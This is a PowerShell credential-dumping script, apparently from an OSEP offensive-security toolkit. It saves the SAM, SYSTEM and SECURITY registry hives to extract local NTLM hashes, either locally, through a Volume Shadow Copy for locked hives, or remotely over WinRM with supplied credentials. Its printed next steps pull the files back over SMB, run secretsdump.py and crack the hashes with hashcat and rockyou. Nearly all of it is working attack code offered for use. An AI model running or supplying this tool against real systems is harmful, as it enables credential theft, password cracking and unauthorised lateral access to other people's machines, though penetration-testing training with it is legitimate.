<#
╔══════════════════════════════════════════════════════════════════════════════╗
║          CUSTOM SAM DUMP — PowerShell Implementation — OSEP                  ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  HOW MIMIKATZ lsadump::sam WORKS UNDER THE HOOD:                             ║
║  1. Reads the SYSTEM registry hive to extract the Boot Key (SysKey)         ║
║  2. Reads the SAM registry hive which contains local user account hashes    ║
║  3. Uses the Boot Key to decrypt the SAM entries                             ║
║  4. Extracts NTLM hashes for each local user                                ║
║                                                                              ║
║  WHAT WE DO:                                                                 ║
║  Method 1: reg save — Dump hives to files, exfiltrate, parse offline        ║
║  Method 2: Volume Shadow Copy — Access locked hives via VSS                  ║
║  Method 3: Remote registry dump — Dump from a remote host                    ║
║                                                                              ║
║  REQUIRES: Local Administrator privileges (or SYSTEM)                        ║
║                                                                              ║
║  USAGE:                                                                      ║
║    . .\ps_mimikatz_sam.ps1                                                  ║
║    Invoke-SAMDump                          # Local dump                      ║
║    Invoke-SAMDump -OutputDir "C:\temp"     # Custom output dir              ║
║    Invoke-SAMDump -Remote -Target 10.10.10.5 -User "CORP\admin" -Pass "pw"  ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# METHOD 1: REG SAVE — Dump Registry Hives (Primary Method)
# ============================================================
# Simplest and most reliable method.
# We use "reg save" to export the SAM, SYSTEM, and SECURITY hives.
# Then transfer them to Kali and parse with secretsdump.py (impacket).

function Invoke-SAMDump {
    param(
        [String]$OutputDir = "C:\Windows\Tasks",  # Writable path
        [Switch]$Remote,
        [String]$Target,
        [String]$User,
        [String]$Pass,
        [Switch]$Cleanup   # Delete dump files after completion
    )
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║      Custom SAM Dump — OSEP Toolkit   ║" -ForegroundColor Cyan
    Write-Host "╚══════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
    
    if ($Remote) {
        Invoke-RemoteSAMDump -Target $Target -User $User -Pass $Pass -OutputDir $OutputDir
        return
    }
    
    # --- Local dump ---
    Write-Host "[*] Method: Local reg save" -ForegroundColor Cyan
    Write-Host "[*] Output: $OutputDir" -ForegroundColor Cyan
    
    # Check admin
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if (-not $isAdmin) {
        Write-Host "[-] NOT running as admin. SAM dump requires admin privileges." -ForegroundColor Red
        return
    }
    
    # Ensure output directory exists
    if (-not (Test-Path $OutputDir)) {
        New-Item -ItemType Directory -Path $OutputDir -Force | Out-Null
    }
    
    $samPath = Join-Path $OutputDir "sam.hive"
    $systemPath = Join-Path $OutputDir "system.hive"
    $securityPath = Join-Path $OutputDir "security.hive"
    
    # Dump SAM hive (contains user account hashes)
    Write-Host "[*] Dumping SAM hive..." -ForegroundColor Yellow
    reg save HKLM\SAM $samPath /y 2>&1 | Out-Null
    if (Test-Path $samPath) {
        Write-Host "[+] SAM saved: $samPath ($((Get-Item $samPath).Length) bytes)" -ForegroundColor Green
    } else {
        Write-Host "[-] Failed to save SAM hive" -ForegroundColor Red
    }
    
    # Dump SYSTEM hive (contains Boot Key needed to decrypt SAM)
    Write-Host "[*] Dumping SYSTEM hive..." -ForegroundColor Yellow
    reg save HKLM\SYSTEM $systemPath /y 2>&1 | Out-Null
    if (Test-Path $systemPath) {
        Write-Host "[+] SYSTEM saved: $systemPath ($((Get-Item $systemPath).Length) bytes)" -ForegroundColor Green
    } else {
        Write-Host "[-] Failed to save SYSTEM hive" -ForegroundColor Red
    }
    
    # Dump SECURITY hive (contains cached domain creds, LSA secrets)
    Write-Host "[*] Dumping SECURITY hive..." -ForegroundColor Yellow
    reg save HKLM\SECURITY $securityPath /y 2>&1 | Out-Null
    if (Test-Path $securityPath) {
        Write-Host "[+] SECURITY saved: $securityPath ($((Get-Item $securityPath).Length) bytes)" -ForegroundColor Green
    } else {
        Write-Host "[-] Failed to save SECURITY hive" -ForegroundColor Red
    }
    
    # Instructions for extraction
    Write-Host ""
    Write-Host "╔══════════════════════════════════════════════════════════╗" -ForegroundColor Green
    Write-Host "║  NEXT STEPS — Transfer to Kali and extract hashes       ║" -ForegroundColor Green
    Write-Host "╠══════════════════════════════════════════════════════════╣" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "║  1. Transfer files to Kali:                              ║" -ForegroundColor Green
    Write-Host "║     # From Kali (if target is reachable):                ║" -ForegroundColor Green
    Write-Host "║     smbclient //TARGET/C$ -U 'user%pass' \              ║" -ForegroundColor Green
    Write-Host "║       -c 'cd Windows\Tasks; get sam.hive; get system.hive; get security.hive' ║" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "║  2. Extract hashes with Impacket:                        ║" -ForegroundColor Green
    Write-Host "║     secretsdump.py -sam sam.hive -system system.hive \   ║" -ForegroundColor Green
    Write-Host "║       -security security.hive LOCAL                      ║" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "║  3. Crack with hashcat:                                  ║" -ForegroundColor Green
    Write-Host "║     hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt ║" -ForegroundColor Green
    Write-Host "║     (-m 1000 = NTLM)                                    ║" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "╚══════════════════════════════════════════════════════════╝" -ForegroundColor Green
    
    if ($Cleanup) {
        Write-Host "[*] (Transfer files first, then re-run with -Cleanup)" -ForegroundColor Yellow
    }
}

# ============================================================
# METHOD 2: VOLUME SHADOW COPY — Access Locked Hives
# ============================================================
# Sometimes reg save fails because the hives are locked.
# Volume Shadow Copy (VSS) creates a snapshot of the disk
# and we can read the hive files from the snapshot.

function Invoke-SAMDumpVSS {
    param(
        [String]$OutputDir = "C:\Windows\Tasks"
    )
    
    Write-Host "[*] Method: Volume Shadow Copy" -ForegroundColor Cyan
    
    # Check admin
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if (-not $isAdmin) {
        Write-Host "[-] VSS requires admin privileges" -ForegroundColor Red
        return
    }
    
    # Create shadow copy
    Write-Host "[*] Creating volume shadow copy..." -ForegroundColor Yellow
    $shadow = (Get-WmiObject -List Win32_ShadowCopy).Create("C:\", "ClientAccessible")
    $shadowId = $shadow.ShadowID
    
    # Get the shadow copy path
    $shadowObj = Get-WmiObject Win32_ShadowCopy | Where-Object { $_.ID -eq $shadowId }
    $shadowPath = $shadowObj.DeviceObject
    
    Write-Host "[+] Shadow copy created: $shadowPath" -ForegroundColor Green
    
    # Copy hive files from the shadow copy
    # The hive files in the shadow aren't locked
    Write-Host "[*] Copying hive files from shadow copy..." -ForegroundColor Yellow
    
    cmd /c "copy ${shadowPath}\Windows\System32\config\SAM $OutputDir\sam.hive" 2>&1 | Out-Null
    cmd /c "copy ${shadowPath}\Windows\System32\config\SYSTEM $OutputDir\system.hive" 2>&1 | Out-Null
    cmd /c "copy ${shadowPath}\Windows\System32\config\SECURITY $OutputDir\security.hive" 2>&1 | Out-Null
    
    # Verify
    @("sam.hive", "system.hive", "security.hive") | ForEach-Object {
        $path = Join-Path $OutputDir $_
        if (Test-Path $path) {
            Write-Host "[+] $_ : $((Get-Item $path).Length) bytes" -ForegroundColor Green
        }
    }
    
    # Delete shadow copy (cleanup)
    Write-Host "[*] Deleting shadow copy..." -ForegroundColor Yellow
    $shadowObj.Delete()
    Write-Host "[+] Shadow copy removed" -ForegroundColor Green
}

# ============================================================
# METHOD 3: REMOTE DUMP — Dump from remote host
# ============================================================
# Uses WinRM to run reg save on a remote machine, then
# copies the files back via SMB.

function Invoke-RemoteSAMDump {
    param(
        [String]$Target,
        [String]$User,
        [String]$Pass,
        [String]$OutputDir = "C:\Windows\Tasks"
    )
    
    Write-Host "[*] Method: Remote dump via WinRM" -ForegroundColor Cyan
    Write-Host "[*] Target: $Target" -ForegroundColor Cyan
    
    $SecPass = ConvertTo-SecureString $Pass -AsPlainText -Force
    $Cred = New-Object System.Management.Automation.PSCredential($User, $SecPass)
    
    # Run reg save on the remote host
    $remoteScript = {
        param($outDir)
        if (-not (Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir -Force | Out-Null }
        reg save HKLM\SAM "$outDir\sam.hive" /y 2>&1 | Out-Null
        reg save HKLM\SYSTEM "$outDir\system.hive" /y 2>&1 | Out-Null
        reg save HKLM\SECURITY "$outDir\security.hive" /y 2>&1 | Out-Null
        
        # Return file sizes as confirmation
        @{
            SAM = if (Test-Path "$outDir\sam.hive") { (Get-Item "$outDir\sam.hive").Length } else { 0 }
            SYSTEM = if (Test-Path "$outDir\system.hive") { (Get-Item "$outDir\system.hive").Length } else { 0 }
            SECURITY = if (Test-Path "$outDir\security.hive") { (Get-Item "$outDir\security.hive").Length } else { 0 }
        }
    }
    
    try {
        $result = Invoke-Command -ComputerName $Target -Credential $Cred `
            -ScriptBlock $remoteScript -ArgumentList $OutputDir
        
        Write-Host "[+] Remote dump complete:" -ForegroundColor Green
        Write-Host "    SAM:      $($result.SAM) bytes" -ForegroundColor Gray
        Write-Host "    SYSTEM:   $($result.SYSTEM) bytes" -ForegroundColor Gray
        Write-Host "    SECURITY: $($result.SECURITY) bytes" -ForegroundColor Gray
        
        # Copy files back via SMB
        Write-Host ""
        Write-Host "[*] Files are on target at: \\$Target\C$\Windows\Tasks\" -ForegroundColor Yellow
        Write-Host "[*] Copy them:" -ForegroundColor Yellow
        Write-Host "    copy \\$Target\C$\Windows\Tasks\sam.hive ." -ForegroundColor White
        Write-Host "    copy \\$Target\C$\Windows\Tasks\system.hive ." -ForegroundColor White
        Write-Host "    copy \\$Target\C$\Windows\Tasks\security.hive ." -ForegroundColor White
        
    } catch {
        Write-Host "[-] Remote dump failed: $_" -ForegroundColor Red
        Write-Host "[!] WinRM may not be enabled on $Target" -ForegroundColor Yellow
    }
}

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          Custom SAM Dump — Loaded Successfully               ║
╠══════════════════════════════════════════════════════════════╣
║  Functions:                                                  ║
║    Invoke-SAMDump        — Local reg save (primary)          ║
║    Invoke-SAMDumpVSS     — Volume Shadow Copy (locked hives) ║
║    Invoke-SAMDump -Remote — Remote dump via WinRM            ║
║                                                              ║
║  Then on Kali:                                               ║
║    secretsdump.py -sam sam.hive -system system.hive LOCAL     ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan
